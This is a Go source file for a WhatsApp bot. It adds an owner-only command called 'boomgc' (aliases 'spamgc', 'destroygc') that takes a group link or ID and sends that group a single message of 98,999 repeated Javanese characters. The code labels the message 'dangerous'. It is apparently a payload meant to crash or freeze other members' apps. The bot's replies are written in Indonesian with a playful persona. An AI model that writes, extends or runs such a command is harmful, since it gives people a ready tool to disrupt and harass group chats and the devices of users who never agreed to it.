// commands/owner/boomgc.go
package owner

import (
	"context"
	"fmt"
	"regexp"
	"strings"
	"time"

	"bot/handlers"
	"bot/i18n"
	"bot/types"
	"bot/utils"

	"go.mau.fi/whatsmeow"
	"go.mau.fi/whatsmeow/proto/waE2E"
	"go.mau.fi/whatsmeow/types"
	"go.mau.fi/whatsmeow/types/events"
	"google.golang.org/protobuf/proto"
)

var boomGCLinkRe = regexp.MustCompile(`chat\.whatsapp\.com/([A-Za-z0-9]+)`)

func init() {
	cmds := []types.Command{
		{
			Name:        "boomgc",
			Aliases:     []string{"boomgroup", "spamgc", "destroygc"},
			Category:    i18n.CatOwner,
			Description: "Send one 98.999-char message to a target group (dangerous). Usage: .boomgc <link_gc|jid_gc>",
			Usage:       ".boomgc <link_gc|jid_gc>",
			GroupOnly:   true,
			OwnerOnly:   true,
			Execute:     cmdBoomGC,
		},
	}
	for _, c := range cmds {
		handlers.RegisterCommand(c)
	}
}

// boomGroup — ONE SendMessage, no presence update, no loop.
func boomGroup(client *whatsmeow.Client, groupJID types.JID) error {
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()

	_, err := client.SendMessage(ctx, groupJID, &waE2E.Message{
		ExtendedTextMessage: &waE2E.ExtendedTextMessage{
			Text: proto.String(strings.Repeat("ꦽ", 98999)),
		},
	})
	return err
}

func cmdBoomGC(client *whatsmeow.Client, msg *events.Message, args []string) {
	if client == nil {
		return
	}

	raw := strings.TrimSpace(strings.Join(args, " "))
	chat := msg.Info.Chat
	isGroup := chat.Server == types.GroupServer

	// ── Wajib grup ──
	if !isGroup {
		_, _ = utils.SendReply(client, chat,
			"✦「 *ɢʀᴜᴘ ᴏɴʟʏ* 」\n"+
				"   ✧ Fitur ini cuma bisa di grup.\n"+
				"   ✧ Bukan di private chat ya~\n\n"+
				"_Hmph... bukan karena aku pelit, cuma... aturannya gitu~_")
		return
	}

	// ── Resolve target ──
	var targetJID types.JID
	switch {
	case raw == "":
		targetJID = chat

	case boomGCLinkRe.MatchString(raw):
		m := boomGCLinkRe.FindStringSubmatch(raw)
		if len(m) < 2 {
			_, _ = utils.SendReply(client, chat,
				"✦「 *ɢᴀɢᴀʟ* 」\n   ✧ Link grup tidak valid.\n\n_Hmph... link-nya bermasalah~_")
			return
		}
		info, err := client.GetGroupInfoFromLink(context.Background(), m[1])
		if err != nil {
			_, _ = utils.SendReply(client, chat,
				"✦「 *ɢᴀɢᴀʟ* 」\n   ✧ Link grup tidak valid / bot belum join.\n\n_Hmph... link-nya nggak bisa diakses~_")
			return
		}
		targetJID = info.JID

	case strings.HasSuffix(raw, "@g.us"):
		jid, err := types.ParseJID(raw)
		if err != nil {
			_, _ = utils.SendReply(client, chat,
				"✦「 *ɢᴀɢᴀʟ* 」\n   ✧ JID grup tidak valid.\n\n_Hmph... targetnya harus grup ya~_")
			return
		}
		targetJID = jid

	default:
		_, _ = utils.SendReply(client, chat,
			"✦「 *ᴄᴀʀᴀ ᴘᴀᴋᴀɪ* 」\n"+
				"   ✧ Format: `.boomgc <link_gc|jid_gc>`\n"+
				"   ✧ Contoh: `.boomgc https://chat.whatsapp.com/XXXXX`\n"+
				"   ✧ Atau: `.boomgc 120363xxx@g.us`\n\n"+
				"_Hmph... targetnya mana dulu dong~\n"+
				"_Bukan karena aku bawel, cuma... biar nggak error~_")
		return
	}

	if targetJID.Server != types.GroupServer {
		_, _ = utils.SendReply(client, chat,
			"✦「 *ɢᴀɢᴀʟ* 」\n   ✧ Target harus grup (@g.us).\n\n_Hmph... targetnya harus grup ya~_")
		return
	}

	// ── Fire ONE payload, then one confirmation/error reply ──
	if err := boomGroup(client, targetJID); err != nil {
		_, _ = utils.SendReply(client, chat, fmt.Sprintf(
			"✦「 *ɢᴀɢᴀʟ* 」\n   ✧ %v\n\n"+
				"_Bukan salahku ya, cuma... API-nya rewel~\n"+
				"_Coba lagi nanti~_", err))
		return
	}

	_, _ = utils.SendReply(client, chat, fmt.Sprintf(
		"✦「 *ʙᴏᴏᴍ ɢᴄ ʙᴇʀʜᴀsɪʟ* 」\n"+
			"   ✧ Target: `%s`\n"+
			"   ✧ Sent: 1 message (98.999 chars)\n\n"+
			"_Hmph... udah, bukan karena aku bangga, cuma... ya, gitu deh~_",
		targetJID.String(),
	))
}
